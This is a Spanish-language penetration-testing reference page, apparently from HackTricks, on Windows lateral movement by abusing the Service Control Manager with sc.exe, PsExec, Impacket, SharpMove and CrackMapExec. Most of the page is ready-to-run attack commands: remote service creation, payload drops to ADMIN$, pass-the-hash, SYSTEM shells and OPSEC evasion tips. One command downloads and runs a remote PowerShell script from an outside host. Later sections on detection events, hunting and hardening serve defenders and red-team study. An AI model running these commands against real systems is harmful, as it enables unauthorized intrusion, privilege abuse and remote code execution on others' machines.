# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Ejecución remota de servicios (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Cómo funcionan

Estas técnicas abusan de forma remota del Administrador de control de servicios de Windows (SCM) a través de SMB/RPC para ejecutar comandos en un host de destino. El Protocolo remoto del Administrador de control de servicios (SCMR) es la interfaz basada en RPC para configurar y controlar servicios de Windows en un equipo remoto. Con permisos suficientes, un operador puede crear o reconfigurar un servicio cuya ruta del binario contenga un comando y, luego, iniciar ese servicio para ejecutarlo de forma remota.<sup>[[5]](#references)</sup> El flujo habitual es:

1. Autenticarse en el destino a través de SMB/RPC (TCP/445); acceder al recurso compartido ADMIN$ si la variante elegida necesita colocar un archivo allí o recuperar resultados.
2. Copiar un ejecutable o especificar una línea de comandos de LOLBAS que ejecutará el servicio.
3. Crear un servicio de forma remota mediante SCM (MS-SCMR sobre \PIPE\svcctl) que apunte a ese comando o binario.
4. Iniciar el servicio para ejecutar la carga útil y, opcionalmente, capturar stdin/stdout mediante una canalización con nombre.
5. Detener el servicio y limpiar (eliminar el servicio y los binarios depositados).

Requirements/prereqs:
- Administrador local en el destino (SeCreateServicePrivilege) o derechos explícitos para crear servicios en el destino.
- SMB (445) accesible y Administración remota de servicios permitida a través del firewall del host; ADMIN$ debe estar disponible para las variantes que lo usan para colocar un archivo o recuperar resultados.
- Restricciones remotas de UAC: con cuentas locales, el filtrado de tokens puede bloquear el acceso de administrador por la red, a menos que se use la cuenta de Administrador integrada o LocalAccountTokenFilterPolicy=1.
- Kerberos frente a NTLM: usar un nombre de host/FQDN permite Kerberos; conectarse mediante IP suele recurrir a NTLM (y puede estar bloqueado en entornos reforzados).

Si no se especifica ninguna cuenta de servicio, `CreateService` usa `LocalSystem`, que tiene amplios privilegios locales. Esto explica el gran impacto de una ejecución de SCM exitosa. No deshabilita por sí sola UAC ni Microsoft Defender: quien realiza la llamada sigue necesitando derechos de SCM remoto, y los controles de los endpoints pueden inspeccionar o bloquear el servicio o la carga útil.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>ScExec/WinExec manual mediante sc.exe

A continuación se muestra un método básico para crear un servicio. La imagen del servicio puede ser un EXE depositado o un LOLBAS como cmd.exe o powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Espera un error de tiempo de espera al iniciar un EXE que no sea un servicio; la ejecución se produce de todos modos.
- Para mantener una mejor OPSEC, prefiere comandos sin archivos (cmd /c, powershell -enc) o elimina los artefactos depositados.

Encontrarás pasos más detallados en: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Herramientas y ejemplos

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe de Sysinternals

- Herramienta de administración clásica que usa SMB para copiar PSEXESVC.exe en ADMIN$, instala un servicio temporal (nombre predeterminado PSEXESVC) y hace de proxy de E/S a través de canalizaciones con nombre.
- Ejemplos de uso:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Puedes iniciarlo directamente desde Sysinternals Live mediante WebDAV:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Deja eventos de instalación/desinstalación del servicio (el nombre suele ser PSEXESVC, salvo que se use -r) y crea C:\Windows\PSEXESVC.exe durante la ejecución.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (similar a PsExec)

- Usa un servicio integrado similar a RemCom. Copia un binario de servicio temporal (normalmente con un nombre aleatorio) a través de ADMIN$, crea un servicio (a menudo, RemComSvc de forma predeterminada) y hace de proxy de E/S a través de una canalización con nombre.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

En Kali, los ejemplos de Impacket pueden estar en `/usr/share/doc/python3-impacket/examples/`. Si no se proporciona una contraseña, la herramienta la solicita. La opción `-k` de Impacket solicita autenticación Kerberos en lugar de NTLM, normalmente mediante la caché de credenciales actual o las credenciales proporcionadas.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Artefactos
- EXE temporal en C:\Windows\ (8 caracteres aleatorios). El nombre del servicio es RemComSvc de forma predeterminada, salvo que se cambie.

### Impacket smbexec.py (SMBExec)

- Crea un servicio temporal que inicia cmd.exe y usa una canalización con nombre para la E/S. Por lo general, evita copiar una carga útil EXE completa; la ejecución de comandos es seminteractiva.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral y SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) implementa varios métodos de movimiento lateral, incluida la ejecución basada en servicios.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) admite la ejecución remota autenticada mediante SCM y otros mecanismos de Windows, como la modificación o creación de servicios.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- También puedes usar CrackMapExec para ejecutar mediante distintos backends (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>Ejecución mediante SCM con SharpMove

La acción de SCM crea un servicio llamado `WindowsDebug` y lo apunta a una carga útil que ya está en el host remoto.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, detección y artefactos

Artefactos habituales en el host o la red al usar técnicas similares a PsExec:
- Eventos de seguridad 4624 (tipo de inicio de sesión 3) y 4672 (privilegios especiales) en el destino para la cuenta de administrador utilizada.
- Eventos de seguridad 5140/5145 de recurso compartido de archivos y de detalles del recurso compartido que muestran el acceso a ADMIN$ y la creación/escritura de binarios de servicio (p. ej., PSEXESVC.exe o un .exe de 8 caracteres aleatorios).
- **Sistema** 7045 del Administrador de control de servicios por la instalación del servicio en el destino: nombres como PSEXESVC, RemComSvc o uno personalizado (`-r` / `-service-name`). Esto demuestra que se instaló un servicio, no que se ejecutara su imagen. Correlacione su marca de tiempo y ruta de imagen con eventos de procesos o, cuando esté disponible, una entrada de precarga de imagen de servicio coincidente.<sup>[[4]](#references)</sup>
- Sysmon 1 (creación de procesos) para services.exe o la imagen del servicio, 3 (conexión de red), 11 (creación de archivos) en C:\Windows\, 17/18 (tubería creada/conectada) para tuberías como \\.\pipe\psexesvc, \\.\pipe\remcom_*, o equivalentes aleatorias.
- Artefacto del registro para el EULA de Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 en el host del operador (si no está suprimido).

Ideas para la búsqueda de amenazas
- Genere alertas sobre instalaciones de servicios cuya ImagePath incluya cmd.exe /c, powershell.exe o ubicaciones TEMP.
- Busque creaciones de procesos cuyo ParentImage sea C:\Windows\PSEXESVC.exe o procesos secundarios de services.exe que se ejecuten como LOCAL SYSTEM y ejecuten shells.
- Marque las tuberías con nombres que terminen en -stdin/-stdout/-stderr o con nombres de tubería conocidos de clones de PsExec.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Solución de problemas habituales
- Se deniega el acceso (5) al crear servicios: no se es realmente administrador local, hay restricciones de UAC remoto para cuentas locales o la protección contra manipulaciones del EDR afecta a la ruta del binario del servicio.
- `The network path was not found (53)` o no se pudo conectar a ADMIN$: el firewall bloquea SMB/RPC o los recursos compartidos administrativos están deshabilitados.
- Kerberos falla, pero NTLM está bloqueado: conéctese usando el nombre de host/FQDN (no la IP), asegúrese de que los SPN sean correctos o proporcione -k/-no-pass con tickets al usar Impacket.
- El inicio del servicio agota el tiempo de espera, pero se ejecutó la carga útil: es lo esperado si no se trata de un binario de servicio real; capture la salida en un archivo o use smbexec para obtener E/S en tiempo real.

## <span class="translation-source-anchor" id="hardening-notes"></span>Notas de refuerzo de seguridad
- Windows 11 24H2 y Windows Server 2025 requieren por defecto la firma SMB para las conexiones salientes (y las entrantes en Windows 11). Esto no afecta al uso legítimo de PsExec con credenciales válidas, pero impide el abuso de retransmisión SMB sin firma y puede afectar a los dispositivos que no admiten la firma.<sup>[[2]](#references)</sup>
- El nuevo bloqueo de NTLM del cliente SMB (Windows 11 24H2/Server 2025) puede impedir la alternativa NTLM al conectarse mediante una dirección IP o a servidores que no usan Kerberos. En entornos reforzados, esto interrumpirá PsExec/SMBExec basados en NTLM; use Kerberos (nombre de host/FQDN) o configure excepciones si es necesario por motivos legítimos.<sup>[[2]](#references)</sup>
- Principio de privilegio mínimo: reduzca al mínimo la pertenencia al grupo de administradores locales, prefiera la administración Just-in-Time/Just-Enough, aplique LAPS y supervise/genere alertas sobre las instalaciones de servicios 7045.

## <span class="translation-source-anchor" id="see-also"></span>Véase también

- Ejecución remota basada en WMI (a menudo con menos archivos):

{{#ref}}
./wmiexec.md
{{#endref}}

- Ejecución remota basada en WinRM:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Refuerzo de la seguridad SMB en Windows Server 2025 y Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Uso de credenciales para tomar el control de equipos Windows: parte 2 (PSExec y servicios)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft: Solución de problemas de reinicios inesperados mediante los registros de eventos del sistema](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications: descripción general del protocolo remoto del Administrador de control de servicios](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - cuenta LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - función `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
